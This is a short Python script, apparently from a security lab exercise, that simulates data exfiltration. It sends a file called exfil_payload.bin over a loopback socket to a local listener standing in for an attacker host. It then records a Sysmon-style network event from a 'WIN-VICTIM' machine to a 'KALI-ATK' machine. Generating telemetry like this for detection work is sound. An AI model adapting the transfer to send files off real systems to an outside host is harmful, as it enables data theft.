import socket, threading, time, os, json

PAYLOAD = "/home/claude/lab/exfil_payload.bin"
RECEIVED = "/home/claude/lab/received_on_attacker.bin"
PORT = 9001
HOST = "127.0.0.1"

received_bytes = 0

def server():
    global received_bytes
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((HOST, PORT))
    s.listen(1)
    conn, addr = s.accept()
    with open(RECEIVED, "wb") as f:
        while True:
            chunk = conn.recv(65536)
            if not chunk:
                break
            f.write(chunk)
            received_bytes += len(chunk)
    conn.close()
    s.close()

t = threading.Thread(target=server)
t.start()
time.sleep(0.5)

start = time.time()
start_iso = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(start))

c = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
c.connect((HOST, PORT))
sent_bytes = 0
with open(PAYLOAD, "rb") as f:
    while True:
        chunk = f.read(65536)
        if not chunk:
            break
        c.sendall(chunk)
        sent_bytes += len(chunk)
c.close()
t.join()
end = time.time()
end_iso = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(end))

event = {
    "event.code": "3",  # Sysmon-style: NetworkConnect
    "event.category": "network",
    "source.ip": "192.168.56.20",   # WIN-VICTIM, per the scenario doc
    "destination.ip": "192.168.56.10",  # KALI-ATK, per the scenario doc
    "destination.port": PORT,
    "network.bytes": sent_bytes,
    "start_time": start_iso,
    "end_time": end_iso,
    "duration_sec": round(end - start, 3),
    "throughput_MBps": round((sent_bytes / 1_000_000) / max(end - start, 0.001), 2),
}

print(json.dumps(event, indent=2))
with open("/home/claude/lab/stage5_network_event.json", "w") as f:
    json.dump(event, f, indent=2)

print(f"\nVerification: sent={sent_bytes} bytes, received_on_other_end={os.path.getsize(RECEIVED)} bytes, match={sent_bytes == os.path.getsize(RECEIVED)}")
